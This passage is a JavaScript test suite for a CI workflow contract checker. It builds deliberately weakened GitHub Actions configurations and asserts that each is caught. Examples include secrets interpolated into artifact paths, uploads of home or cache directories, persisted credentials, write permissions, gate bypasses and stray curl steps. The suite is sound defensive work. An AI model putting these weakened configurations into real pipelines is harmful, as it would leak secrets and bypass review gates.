/**
 * FIX-DEP-006: the CI workflow satisfies its contract, and a deliberately weakened workflow does
 * not (AC-03).
 */
import { readFileSync } from 'node:fs';
import { dirname, join, resolve } from 'node:path';
import { describe, test } from 'node:test';
import assert from 'node:assert/strict';
import { fileURLToPath } from 'node:url';

import {
  ARTIFACT_STEP,
  GATE_COMMAND,
  MEDIA_TOOLS_COMMAND,
  PREPARE_COMMAND,
  REQUIRED_COMMANDS,
  WORKFLOW_PATH,
  WORK_JOBS,
  checkWorkflow,
  jobBlocks,
  jobNeeds,
  jobServices,
  main,
  runCommands,
  stepBlocks,
} from './check-ci-workflow.mjs';
import { E2E_PARTS, INTEGRATION_PARTS } from './ci-suites.mjs';

const repoRoot = resolve(dirname(fileURLToPath(import.meta.url)), '..');
const workflow = readFileSync(join(repoRoot, WORKFLOW_PATH), 'utf8');
const codes = (text) => checkWorkflow(text).map((finding) => finding.code);
// Composed from parts so that no tracked line is itself a connection URL with a password; the
// repository's secret scanner (`pnpm secrets:scan`) reads the git index and would, rightly, refuse it.
const WITH_PASSWORD = ['postgres://fixora', 'hunter2@localhost:5432/fixora_test'].join(':');
/** A credentialed Redis URL assembled from parts, so no complete credential URL is in the source. */
const REDIS_WITH_PASSWORD = ['redis://user', 'secret@localhost:6379/0'].join(':');

describe('the CI workflow', () => {
  test('satisfies the contract: triggers, read-only token, frozen installs, ordered commands per job, the gate, no credential', () => {
    assert.deepEqual(checkWorkflow(workflow), []);
    const jobs = jobBlocks(workflow);
    assert.deepEqual(
      jobs.map((job) => job.id),
      ['static', 'integration', 'browser', 'checks'],
    );
    for (const job of jobs.filter((each) => each.id in WORK_JOBS)) {
      assert.deepEqual(
        runCommands(job.text).filter(
          (command) => command !== PREPARE_COMMAND && command !== MEDIA_TOOLS_COMMAND,
        ),
        [...WORK_JOBS[job.id].commands],
        job.id,
      );
      assert.deepEqual(jobServices(job.text), [...WORK_JOBS[job.id].services], job.id);
    }
    const gate = jobs.find((job) => job.id === 'checks');
    assert.deepEqual(jobNeeds(gate.text), ['static', 'integration', 'browser']);
    assert.deepEqual(runCommands(gate.text), [GATE_COMMAND]);
    assert.equal(main([]), 0);
  });

  test('every root command is required, the install once per work job, the browser suites last', () => {
    assert.equal(REQUIRED_COMMANDS.filter((c) => c === 'pnpm install --frozen-lockfile').length, 3);
    assert.deepEqual(REQUIRED_COMMANDS.slice(-2), ['pnpm e2e:install', 'pnpm ci:e2e']);
    assert.ok(REQUIRED_COMMANDS.includes('pnpm ci:integration'));
    assert.ok(REQUIRED_COMMANDS.includes('pnpm test:architecture'), 'the architecture gate runs');
    assert.equal(GATE_COMMAND, 'test "$RESULTS" = "success success success"');
  });
});

/** The workflow text with one job's block (from its two-space key to the next job) removed. */
function withoutJob(text, id) {
  const start = text.indexOf(`\n  ${id}:\n`);
  assert.ok(start !== -1, id);
  const next = text.slice(start + 1).search(/\n {2}[a-z][a-z0-9_-]*:\n|\n#|\n {2}# /);
  return next === -1
    ? text.slice(0, start + 1)
    : text.slice(0, start + 1) + text.slice(start + 2 + next);
}

describe('the parallel jobs and the gate (owner decision 2026-11-29)', () => {
  const gateNeeds = '    needs: [static, integration, browser]\n';
  const gateIf = '    if: always()\n';

  test('a work job removed, or a fifth job added, changes the job set', () => {
    for (const id of ['static', 'integration', 'browser', 'checks']) {
      const removed = withoutJob(workflow, id);
      assert.ok(!removed.includes(`\n  ${id}:\n`), id);
      assert.ok(codes(removed).includes('CI_JOBS_MISMATCH'), id);
    }
    const extra = workflow.replace(
      '\n  checks:\n',
      '\n  lint-extra:\n    runs-on: ubuntu-latest\n    timeout-minutes: 5\n    steps:\n      - run: pnpm lint\n\n  checks:\n',
    );
    assert.ok(codes(extra).includes('CI_JOBS_MISMATCH'));
  });

  test('the browser job made non-blocking with continue-on-error, at job or step level', () => {
    const jobLevel = workflow.replace(
      '  browser:\n    name: browser\n',
      '  browser:\n    name: browser\n    continue-on-error: true\n',
    );
    assert.ok(jobLevel.includes('continue-on-error'));
    assert.ok(codes(jobLevel).includes('CI_CONTINUE_ON_ERROR'));
    const stepLevel = workflow.replace(
      '      - run: pnpm ci:e2e\n',
      '      - run: pnpm ci:e2e\n        continue-on-error: true\n',
    );
    assert.ok(codes(stepLevel).includes('CI_CONTINUE_ON_ERROR'));
  });

  test('checks not depending on a work job, not always run, or not failing on a red job', () => {
    assert.ok(workflow.includes(gateNeeds) && workflow.includes(gateIf));
    for (const needs of [
      '    needs: [static, integration]\n',
      '    needs: [static, browser]\n',
      '    needs: [static, integration, browser, extra]\n',
      '',
    ]) {
      assert.ok(codes(workflow.replace(gateNeeds, needs)).includes('CI_GATE_WEAKENED'), needs);
    }
    // without if: always(), a failed work job leaves checks skipped, and a skipped required check passes
    for (const condition of ['', '    if: success()\n', "    if: github.event_name == 'push'\n"]) {
      assert.ok(codes(workflow.replace(gateIf, condition)).includes('CI_GATE_WEAKENED'), condition);
    }
    for (const step of ['true', 'test "$RESULTS" != ""', 'echo "$RESULTS"']) {
      assert.ok(
        codes(workflow.replace(`- run: ${GATE_COMMAND}\n`, `- run: ${step}\n`)).includes(
          'CI_GATE_WEAKENED',
        ),
        step,
      );
    }
    const otherResults = workflow.replace(
      "RESULTS: ${{ join(needs.*.result, ' ') }}",
      'RESULTS: success success success',
    );
    assert.ok(codes(otherResults).includes('CI_GATE_WEAKENED'));
    const renamed = workflow.replace('    name: checks\n', '    name: gate\n');
    assert.ok(codes(renamed).includes('CI_GATE_WEAKENED'));
  });

  test('a command dropped from a job, or moved to another job', () => {
    assert.ok(
      codes(
        workflow.replace('      - run: pnpm ci:e2e\n', '      - run: pnpm e2e:install\n'),
      ).includes('CI_COMMANDS_MISMATCH'),
    );
    const dropped = workflow.replace(
      "      - run: pnpm ci:e2e\n        if: steps.scope.outputs.docs_only != 'true'\n",
      '',
    );
    assert.ok(codes(dropped).includes('CI_COMMANDS_MISMATCH'));
    const moved = workflow
      .replace(
        "      - run: pnpm db:validate\n        if: steps.scope.outputs.docs_only != 'true'\n",
        '',
      )
      .replace(
        '      - run: pnpm e2e:install\n',
        "      - run: pnpm db:validate\n        if: steps.scope.outputs.docs_only != 'true'\n      - run: pnpm e2e:install\n",
      );
    assert.ok(codes(moved).includes('CI_COMMANDS_MISMATCH'));
  });

  test('a work job that waits for or can skip itself, lacks a timeout, or has the wrong services', () => {
    const waits = workflow.replace(
      '  browser:\n    name: browser\n',
      '  browser:\n    name: browser\n    needs: [integration]\n',
    );
    assert.ok(codes(waits).includes('CI_JOB_NOT_ALWAYS_RUN'));
    const skips = workflow.replace(
      '  browser:\n    name: browser\n',
      "  browser:\n    name: browser\n    if: github.event_name == 'push'\n",
    );
    assert.ok(codes(skips).includes('CI_JOB_NOT_ALWAYS_RUN'));
    const noTimeout = workflow
      .replace(
        '    name: browser\n    runs-on: ubuntu-latest\n',
        '    name: browser\n    runs-on: ubuntu-latest\n    # no cap\n',
      )
      .replace(/( {2}browser:[\s\S]*?) {4}timeout-minutes: \d+\n/, '$1');
    assert.ok(codes(noTimeout).includes('CI_TIMEOUT_MISSING'));
    const noRedis = workflow.replace(
      '      redis:\n        image: redis:7\n',
      '      cache:\n        image: redis:7\n',
    );
    assert.ok(codes(noRedis).includes('CI_SERVICES_MISMATCH'));
    const mediaInBrowser = workflow.replace(
      '      - run: pnpm e2e:install\n',
      "      - run: pnpm ci:media-tools\n        if: steps.scope.outputs.media_tools == 'true'\n      - run: pnpm e2e:install\n",
    );
    assert.ok(codes(mediaInBrowser).includes('CI_PREPARE_MISPLACED'));
  });

  test('a condition on the gate step, which could skip it', () => {
    const gateStep = `      - run: ${GATE_COMMAND}\n`;
    assert.ok(workflow.includes(gateStep));
    for (const condition of [
      "        if: github.event_name == 'push'\n",
      '        if: failure()\n',
    ]) {
      const weakened = workflow.replace(gateStep, gateStep + condition);
      assert.ok(codes(weakened).includes('CI_GATE_WEAKENED'), condition);
    }
    const leading = workflow.replace(
      gateStep,
      `      - if: always()\n        run: ${GATE_COMMAND}\n`,
    );
    assert.ok(codes(leading).includes('CI_GATE_WEAKENED'));
  });

  test('a defaults block or a shell anywhere', () => {
    const defaults = workflow.replace(
      '\njobs:\n',
      '\ndefaults:\n  run:\n    shell: bash {0}\n\njobs:\n',
    );
    assert.ok(codes(defaults).includes('CI_SHELL_CHANGED'));
    const jobDefaults = workflow.replace(
      '    name: browser\n',
      '    name: browser\n    defaults:\n      run:\n        working-directory: tests\n',
    );
    assert.ok(codes(jobDefaults).includes('CI_SHELL_CHANGED'));
    const stepShell = workflow.replace(
      '      - run: pnpm ci:e2e\n',
      '      - run: pnpm ci:e2e\n        shell: bash {0}\n',
    );
    assert.ok(codes(stepShell).includes('CI_SHELL_CHANGED'));
    const gateShell = workflow.replace(
      `      - run: ${GATE_COMMAND}\n`,
      `      - run: ${GATE_COMMAND}\n        shell: sh -c 'exit 0' {0}\n`,
    );
    assert.ok(codes(gateShell).includes('CI_SHELL_CHANGED'));
  });

  test('a work job using an action outside the allowed list, or a foreign run step', () => {
    const foreignAction = workflow.replace(
      '      - run: pnpm e2e:install\n',
      '      - uses: some-org/upload-anything@v1\n      - run: pnpm e2e:install\n',
    );
    assert.ok(codes(foreignAction).includes('CI_FOREIGN_ACTION'));
    const otherVersion = workflow.replace(
      '      - uses: actions/cache@v4\n',
      '      - uses: actions/cache@main\n',
    );
    assert.ok(codes(otherVersion).includes('CI_FOREIGN_ACTION'));
    const reorderedSetup = workflow.replace(
      '      - uses: pnpm/action-setup@v4\n      - uses: actions/setup-node@v4\n',
      '      - uses: actions/setup-node@v4\n      - uses: pnpm/action-setup@v4\n',
    );
    assert.ok(codes(reorderedSetup).includes('CI_FOREIGN_ACTION'));
    for (const step of ['echo hello', 'node scripts/anything.mjs', 'npx playwright test']) {
      const foreignRun = workflow.replace(
        '      - run: pnpm e2e:install\n',
        `      - run: ${step}\n      - run: pnpm e2e:install\n`,
      );
      assert.ok(codes(foreignRun).includes('CI_FOREIGN_RUN_STEP'), step);
    }
  });

  test('pull requests cancel superseded runs; main runs finish, in order (CI speed, 2026-12)', () => {
    const cancel = "  cancel-in-progress: ${{ github.event_name == 'pull_request' }}\n";
    const group = '  group: ci-${{ github.ref }}\n';
    assert.ok(workflow.includes(cancel) && workflow.includes(group));
    for (const weakened of [
      // every run cancelled again, main included (77 of 155 main runs were, each a skipped deploy)
      workflow.replace(cancel, '  cancel-in-progress: true\n'),
      // one group per main commit: main runs overlap and an older commit can deploy after a newer one
      workflow.replace(
        group,
        "  group: ci-${{ github.event_name == 'pull_request' && github.ref || github.sha }}\n",
      ),
      workflow.replace(cancel, '  cancel-in-progress: false\n'),
      workflow.replace(cancel, ''),
      // a job-level concurrency that cancels anyway
      workflow.replace(
        '    name: browser\n',
        '    name: browser\n    concurrency:\n      group: x\n      cancel-in-progress: true\n',
      ),
    ]) {
      assert.ok(codes(weakened).includes('CI_CONCURRENCY_CHANGED'));
    }
  });

  test('a draft runs no work job, and marking it ready runs the gate (CI speed, 2026-12)', () => {
    const draft = '    if: github.event.pull_request.draft != true\n';
    assert.equal(workflow.split(draft).length - 1, 3);
    for (const weakened of [
      workflow.replace(draft, ''),
      workflow.replace(draft, '    if: false\n'),
      workflow.replace(
        draft,
        "    if: github.event.pull_request.draft != true && github.actor != 'x'\n",
      ),
    ]) {
      assert.ok(codes(weakened).includes('CI_JOB_NOT_ALWAYS_RUN'));
    }
    const types = '    types: [opened, synchronize, reopened, ready_for_review]\n';
    assert.ok(workflow.includes(types));
    for (const weakened of [
      workflow.replace(types, ''),
      workflow.replace(types, '    types: [opened, synchronize, reopened]\n'),
      workflow.replace(types, '    types: [ready_for_review]\n'),
    ]) {
      assert.ok(codes(weakened).includes('CI_TRIGGER_PULL_REQUEST_MISSING'));
    }
  });

  test('the workflow parts are exactly the parts scripts/ci-suites.mjs plans (review m2)', () => {
    assert.equal(WORK_JOBS.integration.parts, `[${INTEGRATION_PARTS.join(', ')}]`);
    assert.equal(WORK_JOBS.browser.parts, `[${Object.keys(E2E_PARTS).join(', ')}]`);
  });

  test('the parts of the integration and browser jobs stay fixed and all run (CI speed, 2026-12)', () => {
    const integration = '        part: [rest, api-1, api-2]\n';
    const browser = '        part: [1, 2, 3, 4]\n';
    assert.ok(workflow.includes(integration) && workflow.includes(browser));
    for (const weakened of [
      workflow.replace(integration, '        part: [rest, api-1]\n'),
      workflow.replace(browser, '        part: [1, 2, 3]\n'),
      workflow.replace('      fail-fast: false\n', '      fail-fast: true\n'),
      workflow.replace('      fail-fast: false\n', ''),
      workflow.replace(browser, browser + '        include:\n          - part: 5\n'),
      workflow.replace(browser, browser + '        node: [22, 24]\n'),
      workflow.replace(
        '    name: static\n',
        '    name: static\n    strategy:\n      fail-fast: false\n      matrix:\n        part: [1]\n',
      ),
    ]) {
      assert.ok(codes(weakened).includes('CI_MATRIX_CHANGED'));
    }
    const part = '          CI_SUITE_PART: ${{ matrix.part }}\n';
    assert.equal(workflow.split(part).length - 1, 2);
    assert.ok(codes(workflow.replace(part, '')).includes('CI_MATRIX_CHANGED'));
    assert.ok(
      codes(workflow.replace(part, "          CI_SUITE_PART: 'rest'\n")).includes(
        'CI_MATRIX_CHANGED',
      ),
    );
  });
});

describe('a weakened workflow is caught (AC-03)', () => {
  test('the integration step replaced by direct turbo calls (the parts and the restore drill live in ci-suites)', () => {
    const line = '      - run: pnpm ci:integration\n';
    assert.ok(workflow.includes(line));
    for (const weakened of [
      '      - run: pnpm test:integration --concurrency=4\n',
      '      - run: pnpm test:integration && pnpm test:integration:recovery\n',
      '      - run: pnpm test:integration --concurrency=8 && pnpm test:integration:recovery\n',
      '      - run: pnpm test:integration:recovery && pnpm test:integration --concurrency=4\n',
    ]) {
      assert.ok(codes(workflow.replace(line, weakened)).includes('CI_COMMANDS_MISMATCH'), weakened);
    }
  });

  test('the concurrent integration step without per-package Redis isolation (CI run time, 2026-11)', () => {
    const line = "          FIXORA_INTEGRATION_REDIS_ISOLATION: '1'\n";
    assert.ok(workflow.includes(line));
    assert.ok(codes(workflow.replace(line, '')).includes('CI_REDIS_ISOLATION_MISSING'));
    // present in the file but not in the integration step's env block: still missing
    const e2eEnv =
      "      - run: pnpm ci:e2e\n        if: steps.scope.outputs.docs_only != 'true'\n        env:\n";
    assert.ok(workflow.includes(e2eEnv));
    const onBrowserStep = workflow.replace(line, '').replace(e2eEnv, e2eEnv + line);
    assert.ok(onBrowserStep.includes(line));
    assert.ok(codes(onBrowserStep).includes('CI_REDIS_ISOLATION_MISSING'));
    const onService = workflow
      .replace(line, '')
      .replace('          POSTGRES_USER: fixora\n', `          POSTGRES_USER: fixora\n${line}`);
    assert.ok(onService.includes(line));
    assert.ok(codes(onService).includes('CI_REDIS_ISOLATION_MISSING'));
    // the line where it belongs passes
    assert.equal(codes(workflow).includes('CI_REDIS_ISOLATION_MISSING'), false);
    assert.ok(
      codes(workflow.replace(line, "          FIXORA_INTEGRATION_REDIS_ISOLATION: '0'\n")).includes(
        'CI_REDIS_ISOLATION_MISSING',
      ),
    );
  });

  test('a missing or reordered command', () => {
    const without = workflow.replace('      - run: pnpm test:architecture\n', '');
    assert.ok(codes(without).includes('CI_COMMANDS_MISMATCH'));
    const reordered = workflow
      .replace('      - run: pnpm lint\n', '')
      .replace('      - run: pnpm build\n', '      - run: pnpm build\n      - run: pnpm lint\n');
    assert.ok(codes(reordered).includes('CI_COMMANDS_MISMATCH'));
  });

  test('an unfrozen install, a foreign step or a tolerated failure', () => {
    assert.ok(
      codes(workflow.replace('pnpm install --frozen-lockfile', 'pnpm install')).includes(
        'CI_COMMANDS_MISMATCH',
      ),
    );
    assert.ok(
      codes(
        workflow.replace(
          '      - run: pnpm lint\n',
          '      - run: pnpm lint\n      - run: curl https://example.com\n',
        ),
      ).includes('CI_FOREIGN_RUN_STEP'),
    );
    assert.ok(
      codes(
        workflow.replace(
          '      - run: pnpm lint\n',
          '      - run: pnpm lint\n        continue-on-error: true\n',
        ),
      ).includes('CI_CONTINUE_ON_ERROR'),
    );
  });

  test('a write permission, a secret, a password or a missing trigger', () => {
    assert.ok(
      codes(workflow.replace('contents: read', 'contents: write')).includes(
        'CI_PERMISSIONS_NOT_READ_ONLY',
      ),
    );
    assert.ok(
      codes(workflow.replace('  pull_request:\n', '')).includes('CI_TRIGGER_PULL_REQUEST_MISSING'),
    );
    assert.ok(
      codes(workflow.replace('      - main\n', '      - develop\n')).includes(
        'CI_TRIGGER_PUSH_MAIN_MISSING',
      ),
    );
    assert.ok(
      codes(workflow.replace('persist-credentials: false', 'persist-credentials: true')).includes(
        'CI_CHECKOUT_PERSISTS_CREDENTIALS',
      ),
    );
    assert.ok(
      codes(
        workflow.replace(
          'DATABASE_URL: postgres://fixora@localhost:5432/fixora_test',
          'DATABASE_URL: ${{ secrets.DATABASE_URL }}',
        ),
      ).includes('CI_READS_SECRET'),
    );
    assert.ok(
      codes(
        workflow.replace(
          'DATABASE_URL: postgres://fixora@localhost:5432/fixora_test',
          `DATABASE_URL: ${WITH_PASSWORD}`,
        ),
      ).includes('CI_DATABASE_URL_MISSING_OR_CREDENTIALED'),
    );
    assert.ok(
      codes(workflow.replace('REDIS_URL: redis://localhost:6379/0', '')).includes(
        'CI_REDIS_URL_MISSING_OR_CREDENTIALED',
      ),
    );
    assert.ok(
      codes(
        workflow.replace(
          'REDIS_URL: redis://localhost:6379/0',
          `REDIS_URL: ${REDIS_WITH_PASSWORD}`,
        ),
      ).includes('CI_REDIS_URL_MISSING_OR_CREDENTIALED'),
    );
    assert.ok(
      codes(
        workflow.replace('POSTGRES_HOST_AUTH_METHOD: trust', 'POSTGRES_PASSWORD: hunter2'),
      ).includes('CI_DATABASE_CREDENTIAL'),
    );
  });

  test('an unreadable path is an error, not a pass', () => {
    assert.equal(main(['.github/workflows/does-not-exist.yml']), 2);
  });
});

describe('the documentation-only scope (2026-11-01)', () => {
  test('only code-only steps are skippable; lint, format:check and test always run', () => {
    for (const always of ['pnpm lint', 'pnpm format:check', 'pnpm test']) {
      const weakened = workflow.replace(
        `      - run: ${always}\n`,
        `      - run: ${always}\n        if: steps.scope.outputs.docs_only != 'true'\n`,
      );
      assert.ok(codes(weakened).includes('CI_CONDITION_NOT_ALLOWED'), always);
    }
    const otherCondition = workflow.replace(
      "      - run: pnpm build\n        if: steps.scope.outputs.docs_only != 'true'\n",
      "      - run: pnpm build\n        if: github.event_name == 'push'\n",
    );
    assert.ok(codes(otherCondition).includes('CI_CONDITION_NOT_ALLOWED'));
  });

  test('the preparation step runs once, right after the install', () => {
    const moved = workflow
      .replace('      - run: pnpm ci:prepare\n        id: scope\n', '')
      .replace(
        '      - run: pnpm build\n',
        '      - run: pnpm ci:prepare\n        id: scope\n      - run: pnpm build\n',
      );
    assert.ok(codes(moved).includes('CI_PREPARE_MISPLACED'));
    const withoutId = workflow.replace('        id: scope\n', '');
    assert.ok(codes(withoutId).includes('CI_CONDITION_NOT_ALLOWED'));
  });

  test('FIX-DIAG-009: the FFmpeg step runs right after the preparation, only on a media change, and nowhere else', () => {
    assert.ok(
      workflow.includes(
        `- run: ${MEDIA_TOOLS_COMMAND}\n        if: steps.scope.outputs.media_tools == 'true'\n`,
      ),
    );
    const unconditional = workflow.replace(
      "      - run: pnpm ci:media-tools\n        if: steps.scope.outputs.media_tools == 'true'\n",
      '      - run: pnpm ci:media-tools\n        if: always()\n',
    );
    assert.ok(codes(unconditional).includes('CI_CONDITION_NOT_ALLOWED'));
    const moved = workflow
      .replace(
        "      - run: pnpm ci:media-tools\n        if: steps.scope.outputs.media_tools == 'true'\n",
        '',
      )
      .replace(
        '      - run: pnpm build\n',
        "      - run: pnpm ci:media-tools\n        if: steps.scope.outputs.media_tools == 'true'\n      - run: pnpm build\n",
      );
    assert.ok(codes(moved).includes('CI_PREPARE_MISPLACED'));
  });
});

describe('the failure-artifact step (owner decision, founder round 32, 2026-11-30)', () => {
  const step = [
    '      - uses: actions/upload-artifact@v4\n',
    "        if: failure() && steps.scope.outputs.docs_only != 'true'\n",
    '        with:\n',
    '          name: e2e-test-results-${{ matrix.part }}\n',
    '          path: |\n',
    '            tests/e2e/test-results\n',
    '            apps/operations/test-results\n',
    '            apps/management/test-results\n',
    '          if-no-files-found: ignore\n',
    '          retention-days: 7\n',
  ].join('');
  const e2eStep =
    "      - run: pnpm ci:e2e\n        if: steps.scope.outputs.docs_only != 'true'\n        env:\n          CI_SUITE_PART: ${{ matrix.part }}\n          DATABASE_URL: postgres://fixora@localhost:5432/fixora_test\n";
  const without = workflow.replace(step, '');
  /** Whether a finding with `code` names `phrase`, so each rule is shown to fire on its own. */
  const names = (text, code, phrase) =>
    checkWorkflow(text).some(
      (finding) => finding.code === code && finding.message.includes(phrase),
    );
  /** The workflow with the step's text changed by `edit`. */
  const changed = (edit) => workflow.replace(step, edit(step));

  test('the real workflow has exactly one, right after the browser suites, and no finding', () => {
    assert.ok(workflow.includes(step));
    assert.equal(workflow.split(ARTIFACT_STEP.action).length, 2, 'once in the file');
    const browser = jobBlocks(workflow).find((job) => job.id === 'browser');
    const steps = stepBlocks(browser.text);
    const at = steps.findIndex((each) => each.uses === ARTIFACT_STEP.action);
    assert.equal(steps[at - 1].run, 'pnpm ci:e2e');
    assert.equal(at, steps.length - 1, 'the last step of the job');
    assert.deepEqual(checkWorkflow(workflow), []);
    // without it the contract still holds (allowed, not required)
    assert.deepEqual(checkWorkflow(without), []);
  });

  test('the action in another work job or in the gate', () => {
    const inStatic = without.replace(
      "      - run: pnpm db:validate\n        if: steps.scope.outputs.docs_only != 'true'\n",
      `      - run: pnpm db:validate\n        if: steps.scope.outputs.docs_only != 'true'\n${step}`,
    );
    assert.ok(inStatic.includes(step));
    assert.ok(names(inStatic, 'CI_ARTIFACT_STEP_MISPLACED', 'belongs only to the browser job'));
    assert.ok(codes(inStatic).includes('CI_FOREIGN_ACTION'));
    const gateStep = `      - run: ${GATE_COMMAND}\n`;
    const inGate = without.replace(gateStep, step + gateStep);
    assert.ok(names(inGate, 'CI_ARTIFACT_STEP_MISPLACED', 'belongs only to the browser job'));
    assert.ok(codes(inGate).includes('CI_GATE_WEAKENED'));
  });

  test('a second upload step', () => {
    const twice = workflow.replace(step, step + step);
    assert.equal(twice.split(ARTIFACT_STEP.action).length, 3);
    assert.ok(names(twice, 'CI_ARTIFACT_STEP_MISPLACED', 'appears at most once'));
  });

  test('the step placed before the browser suites, or not directly after them', () => {
    const before = without.replace(e2eStep, step + e2eStep);
    assert.ok(before.includes(step + e2eStep));
    assert.ok(names(before, 'CI_ARTIFACT_STEP_MISPLACED', 'is the step right after pnpm ci:e2e'));
    const afterInstall = without.replace(
      "      - run: pnpm e2e:install\n        if: steps.scope.outputs.docs_only != 'true'\n",
      `      - run: pnpm e2e:install\n        if: steps.scope.outputs.docs_only != 'true'\n${step}`,
    );
    assert.ok(
      names(afterInstall, 'CI_ARTIFACT_STEP_MISPLACED', 'is the step right after pnpm ci:e2e'),
    );
  });

  test('a different condition, or none', () => {
    for (const condition of [
      'if: always()',
      'if: failure()',
      "if: steps.scope.outputs.docs_only != 'true'",
      "if: success() && steps.scope.outputs.docs_only != 'true'",
      "if: failure() || steps.scope.outputs.docs_only != 'true'",
    ]) {
      const weakened = changed((text) => text.replace(ARTIFACT_STEP.condition, condition));
      assert.ok(names(weakened, 'CI_ARTIFACT_STEP_INVALID', 'its condition is exactly'), condition);
      // a step that is not exact gets no exemption: its action and condition stay refused
      assert.ok(codes(weakened).includes('CI_FOREIGN_ACTION'), condition);
      assert.ok(codes(weakened).includes('CI_CONDITION_NOT_ALLOWED'), condition);
    }
    const none = changed((text) => text.replace(`        ${ARTIFACT_STEP.condition}\n`, ''));
    assert.ok(names(none, 'CI_ARTIFACT_STEP_INVALID', 'its keys are exactly uses, if and with'));
    // the artifact condition on any other step is still refused
    const onCache = workflow.replace(
      '      - uses: actions/cache@v4\n        with:\n          path: ~/.cache/ms-playwright\n',
      `      - uses: actions/cache@v4\n        ${ARTIFACT_STEP.condition}\n        with:\n          path: ~/.cache/ms-playwright\n`,
    );
    assert.ok(names(onCache, 'CI_CONDITION_NOT_ALLOWED', 'only the code-only steps'));
  });

  test('retention above 7 days, not a whole number, or absent', () => {
    for (const days of ['8', '90', '0', '7.5', 'seven']) {
      const weakened = changed((text) =>
        text.replace('retention-days: 7\n', `retention-days: ${days}\n`),
      );
      assert.ok(
        names(
          weakened,
          'CI_ARTIFACT_STEP_INVALID',
          'retention-days is a whole number of at most 7',
        ),
        days,
      );
    }
    const absent = changed((text) => text.replace('          retention-days: 7\n', ''));
    assert.ok(names(absent, 'CI_ARTIFACT_STEP_INVALID', 'its inputs are exactly'));
    assert.deepEqual(
      codes(changed((text) => text.replace('retention-days: 7\n', 'retention-days: 1\n'))),
      [],
    );
  });

  test('if-no-files-found other than ignore, another name, or another input', () => {
    for (const [edit, phrase] of [
      [
        (text) => text.replace('if-no-files-found: ignore', 'if-no-files-found: error'),
        'if-no-files-found: ignore',
      ],
      [
        (text) => text.replace('          if-no-files-found: ignore\n', ''),
        'its inputs are exactly',
      ],
      [
        (text) => text.replace('name: e2e-test-results-${{ matrix.part }}', 'name: anything'),
        'name: e2e-test-results',
      ],
      [(text) => text + '          include-hidden-files: true\n', 'its inputs are exactly'],
      [(text) => text + '          overwrite: true\n', 'its inputs are exactly'],
    ]) {
      assert.ok(names(changed(edit), 'CI_ARTIFACT_STEP_INVALID', phrase), edit.toString());
    }
  });

  test('a path outside the test-results directories of the repository', () => {
    for (const path of [
      '.',
      '..',
      '**',
      '~/.cache',
      '/home/runner',
      '../test-results',
      'tests/e2e',
      'tests/e2e/test-results/**',
      'tests/*/test-results',
      './tests/e2e/test-results',
      '!tests/e2e/test-results',
      '$HOME/test-results',
    ]) {
      const listed = changed((text) =>
        text.replace('            tests/e2e/test-results\n', `            ${path}\n`),
      );
      assert.ok(
        names(listed, 'CI_ARTIFACT_STEP_INVALID', 'path lists only test-results directories'),
        path,
      );
      const inline = changed((text) =>
        text.replace(
          '          path: |\n            tests/e2e/test-results\n            apps/operations/test-results\n            apps/management/test-results\n',
          `          path: ${path}\n`,
        ),
      );
      assert.ok(
        names(inline, 'CI_ARTIFACT_STEP_INVALID', 'path lists only test-results directories'),
        path,
      );
    }
    const noPath = changed((text) =>
      text.replace(
        '          path: |\n            tests/e2e/test-results\n            apps/operations/test-results\n            apps/management/test-results\n',
        '',
      ),
    );
    assert.ok(names(noPath, 'CI_ARTIFACT_STEP_INVALID', 'its inputs are exactly'));
    // inside the path block a "#" line is a path entry, not a comment
    const hashEntry = changed((text) =>
      text.replace(
        '            tests/e2e/test-results\n',
        '            # tests/e2e/test-results\n',
      ),
    );
    assert.ok(names(hashEntry, 'CI_ARTIFACT_STEP_INVALID', 'path lists only test-results'));
  });

  test('a secrets, env or other expression anywhere in the step, or an env block', () => {
    for (const edit of [
      (text) =>
        text.replace('            tests/e2e/test-results\n', '            ${{ secrets.TOKEN }}\n'),
      (text) =>
        text.replace('name: e2e-test-results-${{ matrix.part }}', 'name: e2e-${{ env.SUFFIX }}'),
      (text) =>
        text.replace('name: e2e-test-results-${{ matrix.part }}', 'name: e2e-${{ github.run_id }}'),
      // the part number is the one expression allowed, and only as the whole name's suffix
      (text) =>
        text.replace(
          'name: e2e-test-results-${{ matrix.part }}',
          'name: e2e-test-results-${{ matrix.part }}-${{ github.head_ref }}',
        ),
      (text) => text + '          # ${{ github.token }}\n',
    ]) {
      assert.ok(
        names(changed(edit), 'CI_ARTIFACT_STEP_INVALID', 'no ${{ }} expression'),
        edit.toString(),
      );
    }
    const envBlock = changed((text) => text + '        env:\n          SUFFIX: one\n');
    assert.ok(
      names(envBlock, 'CI_ARTIFACT_STEP_INVALID', 'its keys are exactly uses, if and with'),
    );
    const secret = changed((text) =>
      text.replace('            tests/e2e/test-results\n', '            ${{ secrets.TOKEN }}\n'),
    );
    assert.ok(codes(secret).includes('CI_READS_SECRET'));
    // the expression rule itself, beyond the exact values each input must have
    assert.ok(names(secret, 'CI_ARTIFACT_STEP_INVALID', 'no ${{ }} expression'));
    const inName = changed((text) =>
      text.replace('name: e2e-test-results-${{ matrix.part }}', 'name: e2e-${{ github.run_id }}'),
    );
    assert.ok(names(inName, 'CI_ARTIFACT_STEP_INVALID', 'no ${{ }} expression'));
  });

  test('continue-on-error on the step, or another step key', () => {
    const tolerated = changed((text) => text + '        continue-on-error: true\n');
    assert.ok(names(tolerated, 'CI_ARTIFACT_STEP_INVALID', 'does not continue on error'));
    assert.ok(codes(tolerated).includes('CI_CONTINUE_ON_ERROR'));
    const capped = changed((text) => text + '        timeout-minutes: 1\n');
    assert.ok(names(capped, 'CI_ARTIFACT_STEP_INVALID', 'its keys are exactly uses, if and with'));
  });

  test('another version or another upload action is still foreign', () => {
    for (const action of ['actions/upload-artifact@v3', 'actions/upload-artifact@main']) {
      const other = changed((text) => text.replace(ARTIFACT_STEP.action, action));
      assert.ok(names(other, 'CI_FOREIGN_ACTION', action), action);
      assert.ok(names(other, 'CI_ARTIFACT_STEP_INVALID', 'its first line is'), action);
    }
  });

  // review fix round B1 and M1: YAML the line reader could misread must fail closed
  describe('forms the line reader could misread', () => {
    /** A step YAML accepts but the contract must not: always, the whole checkout, 90 days. */
    const loose = [
      '      - uses: actions/upload-artifact@v4\n',
      '        if: always()\n',
      '        with:\n',
      '          name: anything\n',
      '          path: .\n',
      '          retention-days: 90\n',
    ].join('');
    const unreadable = (text, phrase) => names(text, 'CI_STEPS_UNREADABLE', phrase);

    test('B1 (1): a comment at column 0 or under six spaces inside steps, then a loose step', () => {
      for (const comment of ['# note\n', '  # note\n', '    # note\n']) {
        const hidden = without.replace(e2eStep, e2eStep + comment + loose);
